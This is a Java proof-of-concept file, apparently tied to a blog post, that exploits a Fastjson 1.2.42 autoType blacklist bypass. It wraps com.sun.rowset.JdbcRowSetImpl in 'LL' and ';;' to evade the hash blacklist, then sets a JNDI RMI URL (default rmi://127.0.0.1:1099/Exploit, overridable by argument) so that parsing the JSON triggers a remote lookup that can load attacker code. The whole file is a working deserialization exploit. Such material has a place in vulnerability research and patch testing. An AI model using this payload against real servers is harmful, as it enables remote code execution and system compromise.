package com.nk7.v1242;

import com.alibaba.fastjson.JSON;
import com.alibaba.fastjson.parser.Feature;
import com.alibaba.fastjson.parser.ParserConfig;

/**
 * 博客「1.2.42 绕过」链
 * 使用 LL 和 ;; 绕过单次去除和哈希黑名单。
 * <p>
 * 运行前确保：ParserConfig.getGlobalInstance().setAutoTypeSupport(true);
 */
public class Fastjson1242BypassPoc {

    public static void main(String[] args) {
        // 需要开启 AutoType
        ParserConfig.getGlobalInstance().setAutoTypeSupport(true);

        String jndiUrl = args.length > 0 ? args[0] : "rmi://127.0.0.1:1099/Exploit";
        
        // 方式：LL 和 ;; 双写
        String payload = "{"
                + "\"@type\":\"LLcom.sun.rowset.JdbcRowSetImpl;;\","
                + "\"dataSourceName\":\"" + jndiUrl + "\","
                + "\"autoCommit\":true"
                + "}";

        System.out.println("Payload (LL;;): " + payload);
        try {
            JSON.parseObject(payload, Object.class, Feature.SupportNonPublicField);
        } catch (Exception e) {
            System.out.println(e.getMessage());
        }
    }
}